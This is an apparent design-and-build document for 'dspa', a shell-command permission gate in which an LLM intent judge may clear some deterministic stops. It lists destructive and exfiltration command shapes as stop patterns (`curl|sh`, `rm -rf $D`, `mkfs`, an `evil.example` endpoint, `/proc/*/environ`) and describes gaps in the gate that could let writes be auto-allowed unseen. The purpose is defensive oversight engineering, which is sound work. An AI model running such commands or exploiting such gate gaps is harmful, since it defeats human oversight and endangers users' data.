# dspa intent floor — two-tier floor

Status: **BUILT — released as 3.40.0 (2026-10-20)**; all six steps of §8 are
in (D-a…D-h decided 2026-10-19, §6). 3.41.0 (the prefix-less miss corpus),
3.42.0 (the session READ grant an allow records — a recorded deviation from
D-f) and 3.42.1–3.42.2 (the heredoc body view; the WRITE tier a write-shaped
stop names) follow as build notes in §8. This document proposes re-cutting the
dspa hard gate (`gate/dspa-gate.ts`) along a new axis. It **reverses part of
Q1** (the D7 point-4 paragraph and D11 in `docs/dspa-redesign.md`; the "the
judge never grants over the floor" line in `docs/architecture.md`'s dspa
regime) — that reversal is the point of the document, not a side effect, and
each reversal needs its own recorded decision.

## 1. Philosophy (operator, 2026-10-19)

> dspa shall minimize user friction and judge by intent. The floor misses
> would be best to not prompt the user — however they should still be logged
> for the purpose of improving manual. What the dspa floor must absolutely
> catch is something destructive, such as recursive `rm`; especially an `rm`
> that targets a lot of files — that is too dangerous to judge by intent,
> although the judge usually rejects it.

Reading of it, as this doc applies it: dspa's floor stops divide into

- **ABSOLUTE** — the *destructive* class: what the operation does to the
  filesystem is irreversible and its blast radius is not statically knowable.
  The judge is not consulted for authority (it still runs, D16 advisory,
  because its verdict helps the human read the prompt).
- **MISS** — the *location/opacity* class: the floor could not NAME where the
  operation lands. Not a harm in itself, a verification failure. In dspa this
  goes to the intent judge; it keeps logging to `.log/unresolved.jsonl` so
  the deterministic (manual) side can still be fixed from real data.

Why the miss class is worth giving up: the 2026-10-18/19 unresolved ledger
(23 rows, 13 commands, 17 tokens) is 100% `gate-stop` and 100% user-approved
(18 `yes`, 5 `alwaysPaths`, 0 rejections). 19/23 rows are `/proc` or
`/sys/fs/cgroup` pseudo-fs tokens with one opaque component; 4 are bare vars
(`$fi`, `$d`, `$f`, `$2`). In one sampled session the operator was asked ~23
times about nothing they considered dangerous.

## 2. Floor stop inventory (gate/dspa-gate.ts, current line numbers)

Line numbers are as of this spec's writing (2026-10-19); step 4 moved the
write-bar block above the D7 sentinel pass, so everything below ~860 drifted
by ~+55. "MISS" is now realized as the `misses?: MissFact[]` field — a stop
carries it only when EVERY part of the stop is miss-class (§8 step-4 notes).
Since **3.41.0** a location with nothing static about it IS carried, with
`prefix: ""` (see §4.2's amendment); the old veto dropped the WHOLE miss set in
that case, which is what made 12 ledger rows prompt with no judge attempt.

| Stop reason | Line | Class under this proposal | Note |
|---|---|---|---|
| `runtime location unresolvable (token)` | 481 | **MISS → judged** | the D7 sentinel pass; the whole unresolved-ledger corpus. Built (step 4): carries a miss only when the token has a STATIC prefix to answer with — `runtime working directory unresolvable (cd target not statically knowable)` (line ~1015) carries none, so it never reaches intent. **[Corrected 2026-11-10: it DOES carry a miss now (`withMisses([unresolvedFact(null, marker)])`, `gate/dspa-gate.ts:1256`), so intent runs and can only fault — `<unresolved-cwd>` is never in `pd.unresolved`, hence never asked of the resolver, and `staticPrefixOf` of a marker is `""` (unanchorable). Same practical outcome, different reason; the fold in D24 is what would make it judgeable.** |
| `touches paths outside base (…)` | ~760 | **MISS → judged** | concrete outside path; already names a grantable dir. Built: the read-shaped refs carry `outside-path` misses; a write-shaped one carries none (D-g) |
| `write outside base (…)` | 778 | **MISS → judged** | D18 base-write proxy: fires for ANY heredoc/`-c`/`-e` segment whose base is outside cwd (`baseWriteAccess`, analysis/cwd-tracking.ts:680). Built: carries a `base-write` miss only when no concrete write operand sits outside the write bar (D-g) |
| `outside base (session …)` | 534 | not judged (step 4) | file-branch outside cwd; D-a. The step-4 miss layer is bash-only |
| `write-redirect outside base, not cleaned` | 972 | not judged (step 4) | rm-branch carve-out companion — a redirect IS an out-of-bar write operand (D-g) |
| `full filesystem scan (… /)` | 650 | D-a (noise/leak, not destruction) | |
| `credential pattern (…)` / `unverifiable glob (…)` | 591/593 | **ABSOLUTE** | credential class |
| `dangerous: …` | 577 | **SPLIT — D-b** | one bucket today mixes destructive (`mkfs`, `dd if=`, `git clean -fdx`, `curl\|sh`) with routine (`python`, `node`, `uv`, `tar`, `cp`, `kill`) — config/dangerous-patterns.ts |
| `network egress (…)` | 659 | **SPLIT — D-a (built, 2b)** | fetch judged; upload/opaque absolute (exfil is not intent-verifiable) |
| `untrusted package (…)` / `unvetted run-form option (…)` | 632/641 | D-a (supply chain, not location) | |
| `tool <gate> never auto-allows` | 506 | keep (policy) | |
| rm branch: `rm target not explicit` / `rm -r target is not a file or directory` / `rm target outside base` | 901/911/926 | **ABSOLUTE** | the operator's named case |
| *(absent)* destructive scale — an `rm`/delete that lands on many files | — | **NEW, ABSOLUTE — D-c** | today no stop says how many files a delete reaches |

## 3. What "judged" means mechanically

The floor still runs first and stays deterministic; the relaxation lives in
the fall-through (`gate/fallthrough.ts`), mirroring D19's inverted shape
(D19 *adds* a stop from the judge's write report post-verdict; this *removes*
a miss stop from the same verdict):

1. `checkDspaGate` gains **typed** miss facts instead of only a prose reason:
   `misses: [{ kind: "unresolved" | "outside-path" | "base-write" | "body-write",
   token, role: "read" | "write" }]` on `DspaGateResult`. The prose reason stays for
   the prompt. (`body-write` is 3.49.0 — see the 3.49.0 build note.)
2. `tryDspaAutoAllow`: for a stop whose stops are ALL miss-class, run stage 2
   (its `paths`/`writes` are the only report; stage 1 never reports paths —
   `judge/judge.ts:191-197`) and evaluate the guards (§4). All guards pass +
   stage-2 `approve` + `risk ≤ medium` → auto-allow, tagged
   `dspa: intent over miss stop (<kind>)`, and **one line per token to
   `.log/unresolved.jsonl`** with `outcome: "intent-allowed"` (the manual
   corpus keeps growing; `mode`/reason/session tag included).
3. Any guard fail → the prompt as today, carrying the verdict (D16).
4. Cost: an extra stage-2 call on every miss stop that stage 1 would have
   approved (D22 currently skips stage 2 there). Cheaper than a human prompt.
   3.41.0 adds one more: a stop carrying a `prefix: ""` fact also spends one
   path-resolver call (`judge/path-resolver.ts`), asked only after the verdict
   (a verdict-decline pays nothing) and sharing the resolver's own cache key
   with the prompt path, so a decline that reaches the prompt costs ONE wire
   call, not two. Repeats are uncached by design (D-f: nothing learned about a
   location from a judge answer is persisted).

## 4. Guards on intent-over-miss (proposed; D-d)

1. **Destructive never rides on a miss**: if the command carries any
   delete/truncate/overwrite effect at a location the floor could not name
   (`rm`, `unlink`, `rmdir`, `truncate`, `find -delete`, `> file` where the
   target is the miss), the miss is NOT judged — it stays a stop.
2. **Answer-that-token**: for each miss token, at least one judge-reported
   path must share that token's concrete static prefix (`/proc/$E/stat` →
   some reported path under `/proc/`). A judge that never acknowledged the
   location class cannot vouch for it. This is the omission guard — omission
   is the only way the substitution turns a stop into a silent wrong-location
   allow.3. **Credential ceiling**: a miss token whose static parts name a credential
   class (`warnPaths` names, `/proc/*/environ`, `/proc/*/cmdline`) is not
   judged. Note `/proc/<pid>/environ` appears in the Oct-18 decisions ledger
   as a real stop, and pseudo-fs widening makes it reachable.
4. **Ledger honesty**: a floor miss is never reclassified as a judge
   contextMiss when `floorPaths` is empty (observed 2026-10-19T03:02:28
   sweep.sh row — the ledger masked the parser gap; this note originally said
   10-18, re-checked against `.log/judge.jsonl` on 2026-10-20).
5. **Sanitizer hardening first**: `sanitizeJudgePaths` must drop URL-shaped
   tokens (observed: `http://127.0.0.1:8080` →
   `/mnt/Ndr/Projects/http:/127.0.0.1:8080`, absorbed by cwd coverage).

**Built (2026-10-20).** Guards 1–3 live in `intentGuardFaults`
(`gate/dspa-gate.ts`) — step 4. 4 and 5 are the ledger's own honesty rules, in
`judgePathReport` / `sanitizeJudgePaths` (`judge/paths.ts`) — step 5. **§4.5 was
load-bearing for enforcement, not only for the ledger, and step 4 shipped without
it**: while the sanitizer resolved a URL-shaped token against the cwd, that
cwd-child text satisfied §4.2 for any miss whose static prefix is an ANCESTOR of
the cwd — `cat /Users/u/$V/data` (prefix `/Users/u`) with a report of
`http://127.0.0.1:8080` auto-allowed before the drop, and prompts now.

**§4.2 amendment (3.41.0, G-a/G-b) — two admissible answers, not one.** A miss
with a static anchor is answered as before, by the report naming it. A miss with
`prefix: ""` (`$rc`, `$f` from an unprovable in-list) has no static text for a
report to match, so its ONLY admissible answer is the path resolver's own
per-token answer (`judge/path-resolver.ts`, `resolveUnresolvedPaths`), and every
dir in that answer must land inside the manual read bar (`makeManualBar`). A flat
report never vouches for an unanchored token: `cat $fi notes.md` names `notes.md`,
and accepting that as the answer for `$fi` is exactly the omission hole this guard
closes. No answer, or an answer outside the bar, keeps the stop (fail closed).
The implementation is `anchorAnswer()` — one function feeding both
`intentGuardFaults` and `answeredMissPaths`, so the ledger records the evidence
the guard actually used. `MissAnswers{resolved, inBar}` is threaded from
`tryIntentOverMiss` through `dspaAutoAllowed` for the same reason.

Two anchor rules followed from that, both Darwin-driven and both found by test:

- **Anchors are realpath'd** (`anchorOf`). `sanitizeJudgePaths` runs every report
  through `resolvePathReal`, so a location text threaded from the parse (`cd /etc`
  → `/etc`) was unmatchable on a Mac, where the report says `/private/etc/…`.
  The D-h base-write proxy was therefore unreachable on Darwin — the two tests
  covering it were failing at HEAD for that reason (and two more, §4.1's
  base-write case and the D-h end-to-end, were passing VACUOUSLY: their stop
  carried no misses at all, so the intent path never ran).
- **A write role can come from the redirect structure, not only `writePaths`**.
  For `echo hi > $OUT` the parse records no write operand (there is no location
  to record) and `baseWriteAccess` skips it (`isResolvableTarget("$OUT")` is true
  via `hasRuntimeExpansionText`), so the token arrived as a READ miss and an
  in-bar resolver answer would have cleared a WRITE to a name the floor never
  saw. `checkDspaGate` now collects `redirectTargets` from `tokenizeSegment` +
  `OUT_REDIRECT_RE`/`BARE_REDIRECT_RE` (fd duplication `2>&1`/`>&3` excluded)
  and `unresolvedFact` gives the token role `write` — which §4.1 refuses to
  judge. `echo hi > $OUT` is a stop before and after; what changed is that the
  reason is now the honest one (§4.1, not "the report did not name it").
- **…or from the operand POSITION on a token that names no location at all.**
  `isPathCandidate` accepts a word only when it starts with `/`, `./`, `~` or
  carries `..`, so a var-initial destination (`"$D/$n"`) is minted as an opaque
  ref and nothing else: no location, therefore no `allWrites` entry, therefore no
  `writePaths` entry — and 4.14.0's promise that "the role comes from the parse"
  held only for the spelling with a static prefix. Measured before the fix: `ln -s src
  "$D/$n"` reported a READ miss (an in-bar resolver answer could answer it, and
  `learnedReadGrants` would learn a read grant from it), and `ln -s src
  "$D/link.txt"`, whose `$D` the command assigns, reported a READ outside-path —
  a concrete out-of-bar WRITE that D-g never lets a grant clear.
  `OpaqueRef.write` is set where the parser already knows — the write-operand
  index table, `sort -o/--output`, a write redirect — and travels through
  `resolveOpaqueRefs`: a BOUND ref pushes its concrete location into `writePaths`
  (the write bar and D-g read it there), an UNBOUND one carries the flag on
  `prompt.unresolved`, which `unresolvedFact` turns into role `write`. The marker
  stays out of `writePaths` on purpose: the write bar cannot judge an unknown
  place, and §4.1's veto over unanchored misses is what holds it. Both spellings
  of `ln -s` now stop as `write destination unanchored (…)`; the bound one stops
  as `… ; writes …` with no misses. `cat $F` keeps the read sentence — the
  position decides, never the token's shape.

**§4.2 amendment (3.53.0, round-7 ledger audit) — a folderless report word
joins every folder the command visited, and the two bars read that join in
opposite directions.** The judge reports what it sees: a `make` run after
`cd repo` gets a path reported as `build/out.o` — no folder, because the
compiler's own output names are relative and the judge copies them. Resolved
against the PARSE-time cwd alone (the previous behavior), such a word silently
became a location in the folder the command had left: the ledger row then read
as a path the judge never reported, and the audit could not tell judge noise
from a real blind spot. `reportBases` (`judge/paths.ts`) collects the
unambiguous bases for the call — `pd.cwd` plus every `analysis.effectiveCwds`
entry (a base already resolved to a real folder, not `$X`) — and
`reportJoins` mints each base's join of the word. One report, one join set,
shared by both consumers, with the directions deliberately opposed:

- the **D19 write bar** admits the call only if NO join falls outside the bar —
  a location we guessed has to be safe under EVERY reading of the word, since
  an ambiguous "the write lands there" claim is not a safe auto-allow;
- the **§4.2 / fallthrough answer** accepts if ANY join names the location the
  floor missed — a read needs one witness, not unanimity, and refusing here
  would re-open the hole §4.2 exists to close.

A join is our guess, never the judge's claim, so it never enters
`floorMisses`/`roleFloorMisses` (a guessed path outside the bar would manufacture
a blind spot the command may not even have) and the word that needed guessing is
named on the judge ledger row (`relativeReports`, §7) with every candidate in
`judgePaths` — visible in both directions, never resolved silently. Unresolvable
bases (`$X`, an unresolved cwd) contribute no join: the resolver already owns
those tokens, and minting against them would put a fake folder into the bar.

Evidence for why the guards are not optional — the sampled judge path report
(7 `paths` rows, model local-2/Qwen3.8-Flash-Next) contained: an invented
`/usr/bin/ether-wake` for the text's `/usr/sbin/ether-wake`; a concretized
`/proc/0/smaps_rollup`; the mangled URL above; and one payload reporting 2 of
5 dirs. Precision is demonstrably poor; recall is unmeasured.

**§4.2 amendment (4.3.0, two live prompts) — a miss that names no shell token
is answered by the report, and only by a wholly in-bar one.** `<unresolved-cwd>`
is not a variable. It is what a `cd $VAR` leaves behind when the cd target is not
statically knowable (`d7ResolveSentinel`, `bounds.unbounded`), and every path the
command takes under that unknown base collapses to it. The rule above requires an
unanchored miss to be answered by the path resolver's **per-token** entry — but
this miss has no token: it names a *base*, not a word in the command text, so the
resolver was never asked about it and its entry is empty by construction. Every
such command prompted on every run. Measured live 2026-11-28 on a read-only audit
under `~/.pi` (an always-allowed read, `config/path-rules.ts:allowedReadPaths`):
stage 2 returned `APPROVE (low)` and the prompt still rendered, its entire content
the marker plus an unresolved token the LLM had already placed in `~/.pi` — a
second row for the same place.

The report is admissible for that one shape, under three constraints: the miss's
token is **itself a marker** (a bare `$fi` still owes its own per-token answer —
the attribution rule above is unchanged, and pinned by test), its **role is
read**, and **every** dir of the sanitized report lands inside the manual read
bar: the judge vouches for its whole picture, not for the convenient line. Manual
mode is untouched by construction — `MissAnswers` exists only on the dspa intent
path — so the manual floor keeps prompting, which is the asymmetry the operator
asked for. The unknown location is still written to the unresolved ledger
(`outcome: "intent-allowed"`, `judgePaths` = the dirs that answered it), so the
parser-gap probe keeps counting what it used to be asked about.

The shape that made this dangerous, and the fix shipped with it: under an
unbounded cwd a **relative write operand** (`cd $D && echo hi > out.txt`) lands
under that very marker, and the parse mints no `writePaths` entry for it — so
neither the `writePaths` test nor `redirectTargets` can link target to marker
(`out.txt` vs `<unresolved-cwd>`) and `unresolvedFact` filed the fact as a *read*.
Without a correction the new answer would auto-allow a write to a location the
floor cannot name. `unresolvedFact` now links them by shape: any relative (or
marker-bearing) write operand makes a cwd-marker fact a **WRITE** fact, which §4.1
refuses to judge; an absolute operand (`> /tmp/x`) sits under no unknown base and
leaves the read role alone. Both directions are pinned, gate-level and e2e.

The renderer half of the same two prompts: a location is printed once. Every path
under an unresolvable cd collapses to `<unresolved-cwd>` in the `· outside cwd:`
dir list, which restates the `· unresolved:` row once the judge has placed every
read in the read bar — that marker now drops (a marker with a path tail, and every
marker on the write side, still print). Two passes reporting the same signal
word-for-word (`shell output redirection (can overwrite files)` from the stage and
from the risk evaluator) now render one line.

## 5. Read-bar reality check (why "let the judge name it" is not enough alone)

The manual read bar (`config/path-rules.ts:16`) is cwd ∪ `~/.pi` ∪ pi install
dirs ∪ `/tmp` (+ session grants). `/proc` and `/sys` are **not** in it. So a
name-the-location substitution that then faces the bar would still stop
19/23 rows. Either the pseudo-fs class enters the bar (a scope grant — the
operator's call; needs the credential ceiling of §4.3), or the locations get
**bound** deterministically instead (`EP=$(pgrep …)` → numeric pid → concrete
`/proc/<pid>/stat`). Binding alone still does not converge: the offered
`Always` grant is `/proc/193524`, and the pid changes every run, so that class
needs a class-level entry, not a per-run grant. Both routes keep Q1 intact;
the intent route (§3) is the one that trades determinism for friction.

## 6. Decisions (grill, 2026-10-19)

- **D-a — the non-destructive policy stops stay ABSOLUTE**: `network egress`
  (with the fetch/execute split below), `credential pattern` /
  `unverifiable glob`, `untrusted package` / `unvetted run-form option`,
  `full filesystem scan`, `tool … never auto-allows`, and the file-branch
  `outside base (session …)`. None of them is handed to intent.
  (**Reversed in place for one entry, 2026-11-16**: `credential pattern` is no
  longer absolute when the path sits under a dir the operator **accredited**
  for the session — the stop stands down and stage 2 decides, with the V-c
  ceiling keeping secret stores, standalone keyfiles and pseudo-fs secrets
  absolute. What survived is the rule, not the exception: a location-keyed bar
  may take an operator grant, a stop keyed on a verb, a destination or a blast
  radius may not (`docs/dspa-content-classes.md` §2, V-h of
  `docs/dspa-credential-vouch.md`). It is still never a verdict that outranks a
  bar.)
- **D-b — `dangerous:` (577) is split by entry, not by name.** Absolute
  half: disk/system (`mkfs`, `mount`, `dd if=/of=`, `shutdown`, `reboot`),
  history/worktree (`git push --force`, `git reset --hard`, `git clean
  -fdx`), download-then-execute, and `eval`. Judgeable half: opaque inline
  code (`python3 - <<EOF`, `-c`/`-e`, `sed -i`, `perl -i`) — the operator's
  "the friction is mainly in heredoc" — and the routine `python`/`node`/`uv`/
  `tar`/`cp`/`kill`/`ssh` entries. Mechanism: an `absolute: true` flag on the
  entries in `config/dangerous-patterns.ts`; the gate returns the absolute
  stop only on flagged entries. (Built 2026-10-19: the flag makes the analysis
  tag its hit `[Absolute] <label>` and the gate stops on that tag instead of
  re-matching the table — that is what inherits the analysis's trusted-command,
  version-only and quote-stripping exclusions. See §8 build notes for the
  premise correction.)
  Basis for trusting the heredoc half: the stage-2 packet already carries the
  full command text including heredoc bodies (`judge/packet.ts:239`, D11),
  and D19 already faces the judge's `writes` report against the deterministic
  write bar.
- **D-c — delete scale: static shape flags + a capped count.** Absolute when
  the shape is unbounded or escapes the bars: targets the floor cannot locate
  (`rm -rf $D`, backticks, a quoted `~`, a relative operand under a base the
  parse lost) and deletes whose targets the shell supplies (`find -delete`,
  `find -exec rm`, `xargs rm`, `truncate *`, `git clean -fdx`). Outside the
  temp zone only, the LOCATION shapes are absolute too: deleting the working
  directory itself, a target escaping above it, and a top-level filesystem dir
  (`/`, `/mnt`, `/home`) — a glob only when it is rooted at `/`, because a
  pattern deletes its matches, not its root. Everything else is judged when the
  targets are statically concrete, countable, and inside the bars
  (`rm -r build/*`, `rm -r tmp/something/*`); the capped count rides into the
  judge packet and the prompt (`deletes 312 files, recursive`).
  **Count ceiling outside the temp dirs** (operator 2026-10-19: "the count
  should affect any dir outside of tmp"): more than `DELETE_SCALE_ABSOLUTE`
  (= 50, tunable config constant) matched files outside `allowedWritePaths`
  → absolute. Inside temp dirs the count is informational and the judge
  weighs it. Probe precedent: `fs.globSync` with a cap
  (`analysis/credentials.ts:354-357`, `analysis/bash-parser.ts:496`); a
  recursive count needs a new capped walk. Built 2026-10-19 — the ordering
  consequences (the zone rule beats the location rules) are in the step 3 notes.
- **D-d — no permission-surface allowlist.** Decided at the architecture
  level instead (operator: "make bash take input from floor and judge, then
  present the same write/read for user"): the floor's own deterministic
  `writePaths` must face `insideManualWriteBar` in dspa, exactly as the
  judge's report already does (D19). That closes a real hole — a bash write
  into `~/.pi/agent/settings-ext.json` from the project cwd is stopped today
  only *incidentally*, because `sed -i` is a dangerous context pattern
  (`config/dangerous-patterns.ts:50`): `gate/dspa-gate.ts` never consults
  `outsideWritePaths`/`needsWriteApproval` (consumed only by the manual path,
  `decide/bash-rules.ts:133`, and `ui/prompt-builder.ts`), and `makeManualBar`
  admits every read-allowed dir, `~/.pi` included. With the operand-level
  write bar wired in, gate/config self-modification stops for the same reason
  an `Edit` does — no special path list.
- **D-g — the shape rule: LOCATIONS judged, BARS absolute.** Unknown
  locations (unbound vars, opaque inline code, unknown cd base) go to intent
  to become LOCATIONS; the union set (floor paths ∪ judge paths, sanitized)
  then faces the read bar and the write bar with no leniency. Any out-of-bar
  WRITE → prompt, always, carrying the existing Allow-writes option.
  Out-of-bar READS may auto-allow on intent — that is where `/proc`,
  `/sys/fs/cgroup` and most of the measured friction lives.
  Built 2026-10-20, two qualifications found in the build: (a) an unknown cd
  base with nothing static about it (`cd "$d"`, `cd $D`) has no anchor for a
  report to answer, so that stop never goes to intent — "unknown cd base goes
  to intent" holds only for a base the parse can name statically; (b) the
  bar's write half is enforced on the FACTS, not only on the union set: a miss
  whose role is write faults the guard (§4.1), because a write reaching
  through an unresolvable token (`> $X/log`) never appears in
  `analysis.writePaths` and would otherwise slip past the write bar.
  Kept deliberately: the asymmetry whereby a bash command touching an outside
  path can be judged while a `Read`/`Write`/`Edit` on the same path still
  prompts (file-branch `outside base`, D-a).
- **D-h — the D18 base-write proxy is waived** when stage 2 approves and its
  `writes` report is entirely inside the manual write bar. A body that writes
  out of bar still stops (D19 backstop). Not the `writes: []` variant — a
  heredoc that writes inside the bar should stop prompting.
  Built 2026-10-20: the waiver rides the `base-write` miss fact, and the
  `writes: []` case needs no special case — §4.2's answer-that-token guard
  cannot be satisfied by an empty report. The judge's fresh `writes` report is
  checked against the manual write bar BEFORE the guards (the same
  `judgeWriteOutside` pass the gate-passed path uses), so an out-of-bar write
  produces the identical `write outside base (…)` stop and grant offer.
- **D-f — no escape hatch, no mode.** One behavior, one code path; the
  operator reverts with git if the philosophy turns out wrong ("keep the code
  clean and lean"). Every intent-over-miss allow is logged (§7), so a bad
  class is visible in the ledger without a toggle.
  **3.42.0 amendment (recorded deviation, §8 build notes):** a cleared stop
  whose location the FLOOR named also enters the session READ bar, so its
  repeat is answered by the bar instead of re-asked. D-f's substance is intact
  — no toggle, no mode, nothing durable, no grant minted from a resolver answer
  for an unanchored token — and the learned grants are visible (toast, widget
  `R intent`, `grantedDirs` in the row) and removable (`/halter-forget`).

## 7. Ledger contract after the change

`unresolved.jsonl` keeps its mining role even though dspa stops prompting:

- `outcome: "intent-allowed"` — a miss stop that intent cleared; carries the
  stop kind, the token, the judge's reported paths for that token, and
  whether a prior confirmed resolution existed (`confirmedPrior`).
  **3.41.0 caveat on `judgePaths`**: for an ANCHORED fact it is a subset of the
  judge's report, but for a `prefix: ""` fact it is the path RESOLVER's answer
  for that token (the deterministic binding the guard accepted) — the judge's
  report cannot answer such a fact at all. A row is therefore evidence of "what
  the guard accepted", not a claim about what the model said.
  **3.42.0 addition — `grantedDirs`**: the session READ dirs this allow put in
  the bar (the fast track the row created). Absent when nothing was grantable:
  an unanchored stop, or a write-shaped one. Session-scoped like the store, so
  the field describes that session, not the machine. **3.44.0 correction**: a
  dir whose own text carries a brace is never in that list (and never offered
  as an Always option). `ls ~/{Applications,apps,bin,.local/bin}` is ONE token
  to the parser, so its dirname cut inside the group and yielded
  `$HOME/{Applications,apps,bin,.local` — a grant no shell run can ever
  match, which is why the same command stopped on every run while the real dirs
  stayed ungranted. Refusing it changes no stop (`needsPathApproval` comes from
  the path set, not the dir set); expanding an alternation into its real dirs
  is a floor-model change and stays unbuilt (§9).
- `outcome: "intent-declined"` — the guard set or the verdict kept the stop,
  the operator was prompted, and the row is written AFTER that prompt with
  their answer (`decision`: yes / no / always / alwaysPaths / alwaysFile).
  Built (steps 4–5): both outcomes exist with `missKind` (the class the floor
  assigned), `guard` (what decided — guard fault, verdict, write bar, or no
  verdict), `judgePaths` (the §4.2 match set for THAT token — what the judge
  claimed the location IS; omitted when nothing answered it, which is itself a
  decline whose `guard` names the reason), and `confirmedPrior` (a confirmed
  resolution already covered the location — the operator had vouched for this
  place before intent was asked; `persisted` is the other half, a confirmation
  stored by THIS run — on a declined row, true when the click stored one).
  One sanitized report per attempt feeds the guard and the rows, so a row
  cannot disagree with the decision it records. The row is deferred, not
  duplicated: a prompt that fails before an answer writes nothing (there was
  no decision). The prompt's generic `gate-stop` row skips a token the miss
  ledger already covers, so the deferred row is that token's only line.
- **Row economy is marked, never silent (3.44.0).** `judgePaths` in a row is
  sliced to 8 and the row carries `judgePathsMore` for the remainder; `cmd` is
  sliced to 1000 and carries `cmdCut`. The slice is a ROW concern only — the
  §4.2 guard and the D19 write bar see the full sanitized report, so a long
  report can no longer hide an answer (a false stop) or leave a reported write
  unbarred (writes 9+ of a 12-write report met no bar before this).
- `relativeReports` (3.53.0) — on a `paths` row, the report words that carried no
  folder, present only when the call had more than one base to join them
  against. It marks which entries of `judgePaths` are our guesses (§4.2
  amendment): a row whose paths were all absolute stays unchanged, and the
  decision line carries the joins but not the flag — there the two sides are not
  being compared.
- The manual path's rows are unchanged, so the deterministic fix work keeps a
  live corpus. A floorMiss is never reclassified as a judge contextMiss when
  `floorPaths` is empty (§4.4, built step 5).

## 8. Build order

1. `writePaths` → `insideManualWriteBar` in `checkDspaGate` (D-d): the gap
   fix, no philosophy dependency. Reuse the `writeOutside` stop shape so the
   prompt's Allow-writes option appears unchanged.
2. `absolute: true` flags in `config/dangerous-patterns.ts`; the gate stops
   absolutely only on flagged entries (D-b). Same commit: the
   fetch/execute/upload egress split (D-a).
3. `analysis/delete-scale.ts` — shape flags + capped glob/walk count (D-c),
   the absolute-vs-judged cut, the count into packet and prompt.
4. Typed `misses` on `DspaGateResult`, and the intent-over-miss relaxation in
   `gate/fallthrough.ts` with the §4 guards (D-g, D-h) — the piece that
   changes prompt behavior.
5. Ledger fields (§7), the sanitizer URL guard, floorMiss/contextMiss
   honesty.
6. Docs: amend `docs/dspa-redesign.md` point 4 (the Q1 reversal),
   `docs/architecture.md:471`, CHANGELOG 3.40.0.

Tests: new `test/intent-floor.test.ts`, one case per class from the 23-row
corpus shapes — `/proc/$EP/io`, `cd ~/Strata && python3 - <<EOF`,
`rm -r build/*`, `rm -rf $D`, `curl … | sh`,
`sed -i ~/.pi/agent/settings-ext.json` — plus regression in
`test/dspa.test.ts`.

### Step 2 build notes (2026-10-19)

- **2a, 2b and step 3 are built** (2a: flags + `[Absolute]` tag + the gate's
  absolute-bar stop + the rm carve-out no longer stopping on a bare class label;
  2b: the egress split; 3: `analysis/delete-scale.ts`, D-c — see its own notes
  below). Steps 4-6 (typed `misses` + the intent-over-miss relaxation, the
  ledger fields, the docs) are built — their notes follow.
- **Step 2's premise was measured wrong when I built it.** The plan read as if
  the gate's `dangerous:` stop were the live guard for mkfs/shutdown/`git reset
  --hard`/`eval`. It is not: that stop fires only in the rm branch, so at HEAD
  those commands reached the judge UNPROMPTED (probe: `mkfs.ext4 /dev/sdb`,
  `shutdown -h now`, `eval "$CMD"`, `git reset --hard HEAD~3`,
  `sudo mkfs.ext4 /dev/sdc` all judgeable; `dd` stopped only incidentally on the
  path bar with the sloppy reason `touches paths outside base (/dev/sda); writes
  /dev`). So D-b ADDS stops instead of preserving them — which is what the
  philosophy wanted, but it is not the friction-free no-op the decision text
  implied.
- **Defects found by the probe, fixed in the same commit.** `git clean`'s
  `.*-[fdx]\b` never matched `-fdx` (word boundary after `-f`; no second dash to
  retry) — the label was dead for the dominant form. `sudo` was neither a wrapper
  nor a prefix in the analysis, so the entire pattern table was blind behind it
  (now a pass-through wrapper; operator's caveat: non-interactive `sudo` usually
  dies on the password, so the live shapes are NOPASSWD/cached credentials).
- **FP closed on the live corpus.** The download-and-execute bar stopped two real
  rows of `curl -s localhost:8080/v1/status | python3 -c 'json.load(…)'`; the bar
  is about REMOTE code, so it defers to `isLoopbackEgress` (fail-closed: an
  unprovable host like `"$API/…"` keeps the stop). Ledger replay after the
  change: 0 allow→stop, 0 stop→allow over 520 rows.
- **2b: the classification lives in one function** (`segmentEgress`, gate) with
  three kinds — `fetch` judged, `upload` and `opaque` absolute. The stop site
  reads `net && net.kind !== "fetch" && !isLoopbackEgress(...)`, so D14's
  loopback exemption is untouched and still applies to both kinds (a local POST
  stays judged, an off-box GET stays judged whatever its host).
- **2b reused `destinationHosts` as the disqualifier (D-i) instead of parsing
  the destination again.** The fetch premise ("nothing local leaves") needs a
  destination the parse can READ, so the forms `destinationHosts` already calls
  unresolvable fall to opaque: `-x evil.com:8080`, `socks5://`/`ftp://`, no
  destination at all (`curl -O pkg.tgz`, bare `curl 127.0.0.1`). One new case in
  there: a URL whose HOST contains `$` now returns null (unresolvable) instead of
  a host that merely fails the loopback test. That is what keeps D14's corpus on
  the floor while `http://127.0.0.1:$p/health` — a variable PORT, locality is a
  host question — stays judged. Measured cost ≈ 0: of the 9 curl rows in the
  ledger, the 2 that use `$` are that loopback-health form.
- **2b: the URL catch-all is narrowed to segments whose command the egress
  vocabulary cannot name** (not ALLOW_TABLE, not NETWORK_COMMANDS, not the
  closed-subcommand set `{git,cargo,go}`) — inside that vocabulary a URL literal
  is data: `grep -rn 'http://example.com' docs/`, `sed -i 's|http://a|http://b|'`,
  `git log --grep='http://x'` and a heredoc writing docs that quote a curl example
  are judged, while `my-tool --endpoint https://evil.example/x` still stops,
  naming the offending non-loopback URL rather than the first one in the text.
  That FP class is probe-evidenced: the 520-row replay holds no such row, and its
  single URL-literal stop is the heredoc-body gap filed in §9.
- **2b: the other false-stop class was tokenization.** A whitespace split made
  `-H 'content-type: application/json'` mint the bare target `application/json`,
  which destroyed the loopback proof on 3 live rows; the egress classifier,
  `isLoopbackEgress` and `destinationHosts` are quote-aware now
  (`tokenizeSegment`).
- **2b: the remote-copy family (`scp`/`sftp`/`ftp`/`rsync`) is upload whatever
  its direction.** Parsing inbound vs outbound would risk moving an upload into
  the judged half; the inbound-copy friction is filed in §9 instead.
- **Ledger gotcha for anyone replaying again: `.log/decisions.jsonl` truncates
  `target` at 1000 characters.** A cut heredoc loses its body delimiter, so the
  body lines become segments of the command. That produced the replay's bogus
  `network egress (uv)` row and a bogus outside-base path on a `git fetch` row;
  both judge clean when the complete command is fed. Complete the row (or drop
  it) before believing a replay stop. Since 3.44.0 the unresolved and judge
  ledgers MARK such a row (`cmdCut: true`) — find them with
  `jq 'select(.cmdCut)'`; decisions.jsonl marked its first rows in 3.51.0
  (`targetCut: true`, `jq 'select(.targetCut)'`) — 50 of the 810 rows in the
  2026-11-06 ledger had been cut in silence, which is what made two of its
  egress rows unreplayable.

### Step 3 build notes (2026-10-19)

- **What was built.** `analysis/delete-scale.ts`: `assessDeletes(segments)`
  takes the command's stages, each with the effective base it runs in, and
